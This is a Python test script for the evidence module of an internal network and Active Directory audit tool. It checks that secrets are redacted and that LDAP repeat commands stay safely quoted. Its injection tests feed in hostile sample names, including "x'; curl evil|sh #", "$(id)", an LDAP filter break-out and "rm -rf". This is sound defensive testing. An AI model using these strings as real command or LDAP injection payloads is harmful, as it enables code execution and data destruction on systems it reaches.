#!/usr/bin/env python3
"""Evidence of affected entries (scripts/evidence.py): what a run keeps, what the console shows, and what must never get there.
Called by selftest.py; also runs alone. No network, no real tools."""
from __future__ import annotations

import json
import re
import shlex
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path[:0] = [str(ROOT / "scripts"), str(ROOT / "tests")]
import collectors as C  # noqa: E402
import evidence as E  # noqa: E402

A, B, X = "10.70.0.20", "10.70.0.21", "10.70.0.99"
SECRET, OWN = "Winter-2026!geheim", "corp-ro-7731"
LONG = "\n".join(f"SMB {A} 445 FS01 share{i} READ" for i in range(60))
RAW = {
    "nxc_smb_null_shares": f"SMB {A} 445 FS01 [*] Enumerated shares\nSMB {A} 445 FS01 Share Permissions Remark\n"
                           f"SMB {A} 445 FS01 scans READ,WRITE Password: {SECRET}\n{LONG}\nSMB {X} 445 PC9 [*] Enumerated shares",
    "nxc_smb_null_users": f"SMB {B} 445 NAS [+] Enumerated 2 local users\nSMB {B} 445 NAS -Username- -Last PW Set- -BadPW- -Description-\n"
                          f"SMB {B} 445 NAS backup 2020-01-01 0 pw is {SECRET}",
    "onesixtyone": f"{A} [{OWN}] Printer {OWN} \x1b[31mred\u202e\n{B} [public] Linux nas",
    "nxc_smb_auth_dc": "SMB 10.70.0.10 445 DC01 [+] corp.local\\svc:********",
    "web_versions": f"{A}:443 /owa/?token=abc123 – HTTP 200 server='Microsoft-IIS/10.0'\n{A} exchange: x",
}


def _run() -> dict:
    f = lambda n, *a: {"id": f"NWATCH-{n}", "status": "OPEN", "affected": list(a)}  # noqa: E731
    return {"started": "2026-12-30T01:00:00+01:00", "snmp": {A: [OWN], B: ["public"]}, "nxc": {},
            "ldap": {"weak_flags": [{"user": "kiosk", "uac": 544, "flags": ["password not required"]}]},
            "web": {"exchange": [{"ip": A, "port": 443, "build": "15.2.1", "source": "header"}]},
            "certipy": {"vulns": {"ESC1": ["Web Server"], "ESC8": ["CORP-CA"]}},
            "findings": [f("008", "10.70.0.10"), f("016", f"{A} [(own community name, hidden)]", f"{B} [public]"),
                         f("018", f"{A}: scans (READ,WRITE)", f"{B}: anonymous user list (2)"), f("027", "CORP-CA"), f("029", "template Web Server (ESC1)"),
                         f("052", f"{A}:443 (Exchange 15.2.1)"), f("058", "AD: kiosk (password not required)")]}


def run_all() -> int:
    fails = 0

    def ok(cond, text):
        nonlocal fails
        fails += not cond
        print(f"[{'ok ' if cond else 'FAIL'}] {text}")

    cfg = {"ad": {"domain": "corp.local", "dc_name": "dc01.corp.local", "dc_ip": "10.70.0.10"}}
    with tempfile.TemporaryDirectory() as td:
        raw = Path(td) / "raw"
        raw.mkdir()
        # command lines as people may see them
        r = C.Runner(raw, log=lambda *_: None, runtime=Path(td) / "rt")
        r.run("nxc_smb_banner", ["/bin/echo", "smb", str(raw / "smb_hosts.txt"), "-p", SECRET, "--x", str(Path(td) / "rt" / "pw" / "a1"), "1," * 500], redact=[SECRET])
        c = r.calls["nxc_smb_banner"]
        ok(c["cmd"].startswith("echo smb smb_hosts.txt -p '********' --x '********' ") and len(c["cmd"]) < 200 and c["at"] <= c["end"]
           and SECRET not in json.dumps(r.calls) and td not in json.dumps(r.calls), f"evidence: command line without password, folders and endless lists ({c['cmd'][:70]})")

        for n, t in RAW.items():
            (raw / f"{n}.txt").write_text(t, encoding="utf-8")
        (raw / "2026_Certipy.json").write_text(json.dumps({"Certificate Templates": {"0": {
            "Template Name": "Web Server", "Enrollee Supplies Subject": True, "[!] Vulnerabilities": {"ESC1": "can enroll"}}, "1": {"Template Name": "Other", "Enabled": True}}}))
        d = _run()
        d["evidence"] = E.keep(d, raw, r.calls, {"ldap": ["2026-12-30T01:50:00+01:00", "2026-12-30T01:52:00+01:00"]}, cfg,
                               {k: q[0] for k, q in C.LDAP_QUERIES.items()}, C.load_json_limited)
        d = json.loads(json.dumps(d))
    kept = json.dumps(d["evidence"], ensure_ascii=False)
    ok(SECRET not in kept and "backup" not in kept and OWN not in kept and "abc123" not in kept,
       "evidence: remarks of shares, descriptions of accounts, own SNMP communities and queries of web addresses are not kept")
    ok(X not in kept and "Other" not in kept, "evidence: only hosts and templates with a finding are kept")
    ok(not re.search(r"[\x00-\x1f\x7f-\x9f\u202e]", "".join(x for v in d["evidence"]["lines"].values() for y in v.values() for x in y)), "evidence: no control or direction characters")

    ev = E.Evidence(d)
    of = lambda n: [ev.of(f"NWATCH-{n}", x) for f in d["findings"] if f["id"].endswith(n) for x in f["affected"]]  # noqa: E731
    text = lambda e: "\n".join("".join(t for t, _h in row) for row in e["rows"])  # noqa: E731
    s = of("018")
    ok(len(s[0]["rows"]) == E.MAX_LINES and s[0]["more"] > 0 and "scans   READ,WRITE" in text(s[0]) and "Enumerated 2" in text(s[1]), "evidence: at most 20 lines per entry, and it says that there are more")
    ok(all(of("008") + of("016") + of("029") + of("052")) and "ESC1: can enroll" in text(of("029")[0]) and "own" not in text(of("016")[1]), "evidence: NetExec, onesixtyone, certipy and web requests")
    e58 = of("058")[0]
    ok(e58["at"].endswith("01:50:00+01:00") and "0x000020  PASSWD_NOTREQD" in text(e58) and "(sAMAccountName=kiosk)" in e58["again"] and [t for row in e58["rows"] for t, h in row if h],
       "evidence: LDAP value with its flags, time and a command to repeat")
    ok(not any(x["again"] for x in of("016")) and "-W" in e58["again"] and "ldaps://" in e58["again"], "evidence: no command for SNMP communities; ldapsearch asks for the password and only uses LDAPS")

    # names are written by others: they never leave their place in the command
    for bad in ("x'; curl evil|sh #", "$(id)`id`", "a)(objectClass=*", "-H ldap://evil", 'q"\\q', "*"):
        cmd = E.Evidence({**d, "ldap": {"asrep": [bad]}}).of("NWATCH-057", f"AD: {bad}")["again"]
        argv = shlex.split(cmd.replace(" \\\n", " "))
        flt = argv[argv.index("-b") + 2]
        inner = re.sub(r"\\[0-9a-f]{2}", lambda m: chr(int(m.group()[1:], 16)), flt[len("(sAMAccountName="):-1])
        ok(len(argv) == 11 and inner == bad and not re.search(r"[()*]", flt[len("(sAMAccountName="):-1]), f"evidence: the name {bad!r} stays one quoted value of the filter")
    odd = E.Evidence({**d, "ldap": {"asrep": ["a\nrm -rf"]}}).of("NWATCH-057", "AD: a\nrm -rf")
    ok(odd and not odd["again"] and "\n" not in text(odd).split("sAMAccountName", 1)[1].split("userAccountControl")[0][:-1], "evidence: a name with a line break gets no command and stays on one line")

    # older results and damaged ones
    old = {k: v for k, v in d.items() if k != "evidence"}
    e = E.Evidence(old).of("NWATCH-058", "AD: kiosk (password not required)")
    ok(e and not e["at"] and not e["cmd"] and not e["again"] and e["run"], "evidence: a run of an older version shows what its result holds, without command and time")
    ids = [f"NWATCH-{n:03d}" for n in range(1, 64)]
    for junk in ({"evidence": ["x"], "hosts": [], "nxc": "x", "ldap": 7, "sysvol": "x"}, {"evidence": {"lines": 1, "calls": 2, "steps": 3, "ad": 4}}, {}):
        ok(not any(E.Evidence(junk).of(i, t) for i in ids for t in (A, f"{A}:443", "AD: x (y)", "SYSVOL: x: y (line 1, z)", "")), "evidence: unusable data shows nothing and stops nothing")

    # a whole run against the fake domain controller: passwords in SYSVOL and description fields stay out
    import readonly_test as RT
    with tempfile.TemporaryDirectory() as td:
        ad, _out = RT.whole_run(Path(td))
    ev = E.Evidence(ad)
    got = {f["id"]: [ev.of(f["id"], x) for x in f["affected"]] for f in ad["findings"] if f["affected"]}
    miss = [i for i, v in got.items() if not all(v)]
    ok({f"NWATCH-{n:03d}" for n in range(55, 64)} <= set(got) and not miss, f"evidence: every entry of the AD checks 055 to 063 has it {miss or ''}")
    ok(all(x["at"] and x["end"] for v in got.values() for x in v), "evidence: with the time of the query")
    ok(not any(x["again"] for i in ("055", "056", "059") for x in got[f"NWATCH-{i}"]), "evidence: findings about passwords have no command to repeat")
    ok(RT.PW not in json.dumps([got, ad], ensure_ascii=False) and RT.CPW not in json.dumps([got, ad]), "evidence: no password in it")
    return fails


if __name__ == "__main__":
    n = run_all()
    print("Result:", "PASSED" if not n else f"{n} failures")
    sys.exit(1 if n else 0)
